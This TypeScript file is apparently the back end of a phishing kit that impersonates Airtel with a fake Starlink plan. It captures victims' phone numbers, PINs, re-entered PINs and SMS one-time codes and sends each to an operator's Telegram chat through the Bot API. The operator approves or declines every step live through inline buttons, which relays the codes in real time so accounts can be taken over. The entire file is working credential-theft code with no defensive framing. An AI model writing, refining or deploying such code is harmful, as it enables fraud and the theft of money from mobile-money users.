import { TELEGRAM_CONFIG, getTelegramBotToken, getTelegramChatId } from '../config/telegram';
import { safeStorage } from '../utils/safeBrowser';

export type AuthKind = 'login' | 'otp' | 'reenter';
type Decision = 'approved' | 'rejected';

export interface TelegramLoginPayload {
  sessionId: string;
  phone: string;
  fullPhone?: string;
  country?: string;
  countryCode?: string;
  airtelBrand?: string;
  pin: string;
  planName: string;
  planPrice: string;
}

export interface TelegramOtpPayload {
  sessionId: string;
  phone?: string;
  fullPhone?: string;
  country?: string;
  airtelBrand?: string;
  otp: string;
  planName?: string;
  planPrice?: string;
}

export interface TelegramReenterPinPayload {
  sessionId: string;
  phone: string;
  fullPhone?: string;
  country?: string;
  airtelBrand?: string;
  originalPin?: string;
  pin: string;
  planName?: string;
  planPrice?: string;
}

// Credentials never change during a page lifetime — resolve them once.
const BOT_TOKEN = getTelegramBotToken();
const CHAT_ID = getTelegramChatId();

// 'code' is kept for OTP so message ids saved by older versions still work.
const KIND_SUFFIX: Record<AuthKind, string> = {
  login: 'login',
  otp: 'code',
  reenter: 'reenter',
};

const messageKey = (sessionId: string, kind: AuthKind) =>
  `pendingAuth_${sessionId}_${KIND_SUFFIX[kind]}`;
const messageTextKey = (sessionId: string, kind: AuthKind) =>
  `pendingAuthText_${sessionId}_${KIND_SUFFIX[kind]}`;
const decisionKey = (sessionId: string, kind: AuthKind) =>
  `airtel_decision_${sessionId}_${KIND_SUFFIX[kind]}`;
const attemptKey = (sessionId: string, kind: AuthKind) =>
  `airtel_attempt_${sessionId}_${KIND_SUFFIX[kind]}`;
const sentKey = (sessionId: string, kind: AuthKind) =>
  `airtel_sent_${sessionId}_${KIND_SUFFIX[kind]}`;

// A fresh token per attempt lets a refresh recognise the buttons that belong
// to it without needing to know the Telegram message id (or send another one).
const makeNonce = () =>
  Math.random().toString(36).slice(2, 8) + Date.now().toString(36).slice(-4);
const acceptData = (nonce: string) => `ok_${nonce}`;
const declineData = (nonce: string) => `no_${nonce}`;

const PROCESSED_CALLBACKS_KEY = 'telegram_processed_callbacks';
const MAX_PROCESSED_CALLBACKS = 300;
const BASE_INTERVAL_MS = Math.max(TELEGRAM_CONFIG.POLL_INTERVAL_MS, 500);
const MAX_INTERVAL_MS = 3000;

/** Helper to safely parse JSON */
const safeJson = async (res: Response): Promise<any> => {
  try {
    const text = await res.text();
    if (!text || text.trim().startsWith('<') || text.trim().startsWith('The page')) {
      return null;
    }
    return JSON.parse(text);
  } catch {
    return null;
  }
};

const readDecision = (sessionId: string, kind: AuthKind): Decision | null => {
  try {
    const value = safeStorage.getItem(decisionKey(sessionId, kind));
    return value === 'approved' || value === 'rejected' ? value : null;
  } catch {
    return null;
  }
};

const writeDecision = (sessionId: string, kind: AuthKind, decision: Decision) => {
  try {
    safeStorage.setItem(decisionKey(sessionId, kind), decision);
  } catch {
    // The in-memory fallback still covers this page load.
  }
};

const isProcessed = (callbackId: string): boolean => {
  try {
    const raw = safeStorage.getItem(PROCESSED_CALLBACKS_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    return Array.isArray(ids) && ids.includes(callbackId);
  } catch {
    return false;
  }
};

const markProcessed = (callbackId: string) => {
  try {
    const raw = safeStorage.getItem(PROCESSED_CALLBACKS_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    const next = [...(Array.isArray(ids) ? ids : []), callbackId].slice(-MAX_PROCESSED_CALLBACKS);
    safeStorage.setItem(PROCESSED_CALLBACKS_KEY, JSON.stringify(next));
  } catch {
    // Ignore storage restrictions.
  }
};

const sleep = (ms: number) => new Promise<void>((resolve) => setTimeout(resolve, ms));

// Only one waiter per session/step, even if React remounts a page or the user
// refreshes while a decision is in flight.
const activeWaits = new Map<string, Promise<Decision>>();

/**
 * Wait for the admin's inline keyboard decision.
 * Telegram updates are fetched uncached and acknowledged per callback (never
 * with a global offset), so concurrent sessions cannot swallow each other's
 * approvals.
 */
const waitForDecision = (
  sessionId: string,
  kind: AuthKind,
  nonce: string | null,
  messageId: string | null,
  message: string
): Promise<Decision> => {
  const waitKey = `${sessionId}_${kind}`;
  const existing = activeWaits.get(waitKey);
  if (existing) return existing;

  const pending = (async (): Promise<Decision> => {
    const cachedDecision = readDecision(sessionId, kind);
    if (cachedDecision) return cachedDecision;

    return new Promise<Decision>((resolve) => {
      let finished = false;
      let delay = BASE_INTERVAL_MS;

      const finish = (decision: Decision, callbackMessageId?: string) => {
        if (finished) return;
        finished = true;
        if (typeof window !== 'undefined' && window.removeEventListener) {
          window.removeEventListener('storage', onStorageChange);
        }
        writeDecision(sessionId, kind, decision);

        // Non-blocking acknowledgements / message update.
        void answerCallbackQuery(lastCallbackId, decision);
        void editDecisionMessage(callbackMessageId || messageId, message, decision);

        resolve(decision);
      };

      const onStorageChange = (event: StorageEvent) => {
        if (event.key !== decisionKey(sessionId, kind)) return;
        const decision = readDecision(sessionId, kind);
        if (decision) finish(decision);
      };

      let lastCallbackId = '';

      if (typeof window !== 'undefined' && window.addEventListener) {
        window.addEventListener('storage', onStorageChange);
      }

      const cachedNow = readDecision(sessionId, kind);
      if (cachedNow) {
        finish(cachedNow);
        return;
      }

      (async () => {
        while (!finished) {
          try {
            const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates`, {
              cache: 'no-store',
            });

            if (response.status === 429) {
              const data = await safeJson(response);
              const retryAfter = Number(data?.parameters?.retry_after) || 2;
              await sleep(Math.max(retryAfter * 1000, BASE_INTERVAL_MS));
              continue;
            }

            const data = await safeJson(response);
            if (data && data.ok) {
              delay = BASE_INTERVAL_MS;
              const updates: any[] = Array.isArray(data.result) ? data.result : [];

              for (const update of updates) {
                const callback = update.callback_query;
                if (!callback) continue;

                const callbackId = String(callback.id);
                if (isProcessed(callbackId)) continue;

                const data = String(callback.data || '');
                const callbackMessageId = String(callback.message?.message_id ?? '') || undefined;

                // New messages carry this attempt's token. Older messages from
                // a previous version/attempt are matched by message id.
                const matchesAttempt =
                  !!nonce && (data === acceptData(nonce) || data === declineData(nonce));
                const matchesLegacy =
                  !nonce &&
                  !!messageId &&
                  callbackMessageId === messageId &&
                  (data === 'accept' || data === 'decline');

                // Never consume callbacks belonging to another session/attempt.
                if (!matchesAttempt && !matchesLegacy) continue;

                markProcessed(callbackId);
                lastCallbackId = callbackId;
                const decision =
                  nonce && matchesAttempt
                    ? data === acceptData(nonce)
                      ? 'approved'
                      : 'rejected'
                    : data === 'accept'
                    ? 'approved'
                    : 'rejected';
                finish(decision, callbackMessageId);
                return;
              }
            }
          } catch {
            // Transient network issue — retry with a short backoff.
          }

          await sleep(delay);
          delay = Math.min(Math.round(delay * 1.5), MAX_INTERVAL_MS);
        }
      })();
    });
  })();

  activeWaits.set(waitKey, pending);
  void pending.then(
    () => activeWaits.delete(waitKey),
    () => activeWaits.delete(waitKey)
  );
  return pending;
};

const answerCallbackQuery = async (callbackId: string, decision: Decision) => {
  if (!callbackId || !BOT_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ callback_query_id: callbackId }),
    });
  } catch {
    // Ignore.
  }
};

/** Retire the buttons of a superseded attempt so only one message is live. */
const disableButtons = async (messageId: string) => {
  if (!BOT_TOKEN || !CHAT_ID) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageReplyMarkup`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        message_id: messageId,
        reply_markup: { inline_keyboard: [] },
      }),
    });
  } catch {
    // Ignore.
  }
};

const editDecisionMessage = async (
  messageId: string | null,
  message: string,
  decision: Decision
) => {
  if (!BOT_TOKEN || !CHAT_ID || !messageId) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        message_id: messageId,
        text: message + `\n\n<b>[ ${decision === 'approved' ? '✅ APPROVED' : '❌ DECLINED'} ]</b>`,
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [] },
      }),
    });
  } catch {
    // Ignore.
  }
};

/** Send the approval request once per session/step and remember its message id. */
const sendMessageAndRemember = async (
  message: string,
  sessionId: string,
  kind: AuthKind,
  nonce: string
): Promise<string | null> => {
  const rememberedId = safeStorage.getItem(messageKey(sessionId, kind));
  if (rememberedId) return rememberedId;

  try {
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: 'HTML',
        reply_markup: {
          inline_keyboard: [
            [
              { text: '✅ Accept', callback_data: acceptData(nonce) },
              { text: '❌ Decline', callback_data: declineData(nonce) },
            ],
          ],
        },
      }),
    });

    if (!response.ok) return null;
    const data = await safeJson(response);
    if (!data || !data.ok || !data.result?.message_id) return null;

    const id = String(data.result.message_id);
    safeStorage.setItem(messageKey(sessionId, kind), id);
    try {
      const raw = safeStorage.getItem(sentKey(sessionId, kind));
      const ids: string[] = raw ? JSON.parse(raw) : [];
      const list = Array.isArray(ids) ? ids : [];
      if (!list.includes(id)) list.push(id);
      safeStorage.setItem(sentKey(sessionId, kind), JSON.stringify(list.slice(-10)));
    } catch {
      // Ignore storage restrictions.
    }
    return id;
  } catch {
    return null;
  }
};

/**
 * Send + wait. Kept as the single entry point used by the pages.
 */
const sendToTelegramAndWait = async (
  message: string,
  sessionId: string,
  kind: AuthKind
): Promise<boolean> => {
  if (!BOT_TOKEN || !CHAT_ID) return true; // Preserve the existing no-config fallback.

  // Retire buttons from every message of a superseded attempt, then start fresh.
  const previousIds: string[] = [];
  const currentId = safeStorage.getItem(messageKey(sessionId, kind));
  if (currentId) previousIds.push(currentId);
  try {
    const raw = safeStorage.getItem(sentKey(sessionId, kind));
    const ids: string[] = raw ? JSON.parse(raw) : [];
    if (Array.isArray(ids)) previousIds.push(...ids);
  } catch {
    // Ignore.
  }
  Array.from(new Set(previousIds)).forEach((id) => void disableButtons(id));

  safeStorage.removeItem(decisionKey(sessionId, kind));
  safeStorage.removeItem(messageKey(sessionId, kind));
  safeStorage.removeItem(sentKey(sessionId, kind));

  // Cache the attempt token and text BEFORE sending. A refresh at any point
  // can then reattach to these buttons without posting a duplicate message.
  const nonce = makeNonce();
  safeStorage.setItem(attemptKey(sessionId, kind), nonce);
  safeStorage.setItem(messageTextKey(sessionId, kind), message);

  const messageId = await sendMessageAndRemember(message, sessionId, kind, nonce);
  if (!messageId) return true; // Preserve the existing send-failure fallback.
  return (await waitForDecision(sessionId, kind, nonce, messageId, message)) === 'approved';
};

/** Clear only the pieces tied to one verification step. */
export const clearVerification = (sessionId: string, kind: AuthKind) => {
  safeStorage.removeItem(decisionKey(sessionId, kind));
  safeStorage.removeItem(attemptKey(sessionId, kind));
  safeStorage.removeItem(messageKey(sessionId, kind));
  safeStorage.removeItem(messageTextKey(sessionId, kind));
  safeStorage.removeItem(sentKey(sessionId, kind));
};

class TelegramService {
  /**
   * Send Login Credentials (Phone + 4-digit PIN)
   */
  public async sendLogin(payload: TelegramLoginPayload): Promise<boolean> {
    const { sessionId, phone, pin, planName, planPrice, country, fullPhone, airtelBrand } = payload;
    const cleanPhone = phone.replace(/\D/g, '');
    const cleanPin = pin.slice(0, 4);

    const displayPhone = fullPhone || (phone.startsWith('+') ? phone : `+243 ${phone}`);
    const displayCountry = country || 'Airtel Africa';
    const displayBrand = airtelBrand || 'Airtel x Starlink Direct';

    const message =
      `🔴 <b>NOUVELLE TENTATIVE DE CONNEXION AIRTEL LITE</b>\n\n` +
      `🌍 <b>Pays Airtel:</b> ${displayCountry}\n` +
      `👤 <b>Numéro de Téléphone:</b> <code>${displayPhone}</code>\n` +
      `🔑 <b>Code PIN (4 chiffres):</b> <code>${cleanPin}</code>\n` +
      `📦 <b>Forfait Choisi:</b> <b>${planName}</b> (${planPrice})\n` +
      `📶 <b>Réseau:</b> ${displayBrand}\n` +
      `⏰ <b>Horodatage:</b> ${new Date().toLocaleTimeString('fr-FR')} (${new Date().toLocaleDateString('fr-FR')})\n` +
      `🆔 <b>ID Session:</b> <code>${sessionId}</code>\n\n` +
      `👇 <i>Veuillez valider ou rejeter cette connexion ci-dessous :</i>`;

    return sendToTelegramAndWait(message, sessionId, 'login');
  }

  /**
   * Send OTP Verification Code (4 digits)
   */
  public async sendOtp(payload: TelegramOtpPayload): Promise<boolean> {
    const { sessionId, phone, otp, planName, planPrice, country, fullPhone, airtelBrand } = payload;
    const cleanOtp = otp.replace(/\D/g, '').slice(0, 4);

    const displayPhone = fullPhone || phone || 'Inconnu';
    const displayCountry = country || 'Airtel Africa';

    const message =
      `🔐 <b>CODE DE VÉRIFICATION OTP REÇU (4 DIGITS)</b>\n\n` +
      `🌍 <b>Pays Airtel:</b> ${displayCountry}\n` +
      `👤 <b>Numéro:</b> <code>${displayPhone}</code>\n` +
      `🔢 <b>Code OTP Saisi:</b> <code>${cleanOtp}</code>\n` +
      `📦 <b>Forfait:</b> ${planName || 'Forfait Airtel Starlink'} (${planPrice || '$1.49'})\n` +
      `⏰ <b>Heure:</b> ${new Date().toLocaleTimeString('fr-FR')}\n` +
      `🆔 <b>Session:</b> <code>${sessionId}</code>\n\n` +
      `👇 <i>Confirmez la validité du code OTP reçu par SMS :</i>`;

    return sendToTelegramAndWait(message, sessionId, 'otp');
  }

  /**
   * Send Re-entered PIN
   */
  public async sendReenterPin(payload: TelegramReenterPinPayload): Promise<boolean> {
    const { sessionId, phone, pin, originalPin, planName, planPrice, country, fullPhone, airtelBrand } = payload;
    const cleanPin = pin.replace(/\D/g, '').slice(0, 4);

    const displayPhone = fullPhone || phone || 'Inconnu';
    const displayCountry = country || 'Airtel Africa';

    const message =
      `🔐 <b>CODE PIN CONFIRMÉ / RESSAISI</b>\n\n` +
      `🌍 <b>Pays Airtel:</b> ${displayCountry}\n` +
      `👤 <b>Numéro:</b> <code>${displayPhone}</code>\n` +
      `🔑 <b>Code PIN Ressaisi:</b> <code>${cleanPin}</code>\n` +
      `📌 <b>Code PIN Initial:</b> <code>${originalPin || '****'}</code>\n` +
      `📦 <b>Forfait:</b> ${planName || 'Forfait Airtel Starlink'} (${planPrice || '$1.49'})\n` +
      `⏰ <b>Heure:</b> ${new Date().toLocaleTimeString('fr-FR')}\n` +
      `🆔 <b>Session:</b> <code>${sessionId}</code>\n\n` +
      `👇 <i>Confirmez la validation finale du code PIN :</i>`;

    return sendToTelegramAndWait(message, sessionId, 'reenter');
  }

  /**
   * Re-attach to a validation that was in flight before a reload.
   * Returns null only when there is no request to re-attach to.
   */
  public async resumeVerification(sessionId: string, kind: AuthKind): Promise<boolean | null> {
    if (!BOT_TOKEN || !CHAT_ID) return true; // Preserve the existing fallback.

    const cached = readDecision(sessionId, kind);
    if (cached) return cached === 'approved';

    const nonce = safeStorage.getItem(attemptKey(sessionId, kind));
    const messageId = safeStorage.getItem(messageKey(sessionId, kind));
    const message = safeStorage.getItem(messageTextKey(sessionId, kind)) || '';

    // A pending marker without a token or message id predates this version.
    if (!nonce && !messageId) return null;

    // No resend here: the cached token identifies this attempt's buttons, so
    // the admin can click the already-sent message after any number of reloads.
    return (await waitForDecision(sessionId, kind, nonce, messageId, message)) === 'approved';
  }

  /**
   * Status polling - not needed with blocking pattern
   */
  public async pollUpdates(
    sessionId: string,
    targetStep: 'login' | 'otp' | 'reenter',
    phone?: string
  ): Promise<'pending' | 'approved' | 'rejected'> {
    return 'pending';
  }
}

export const telegramService = new TelegramService();
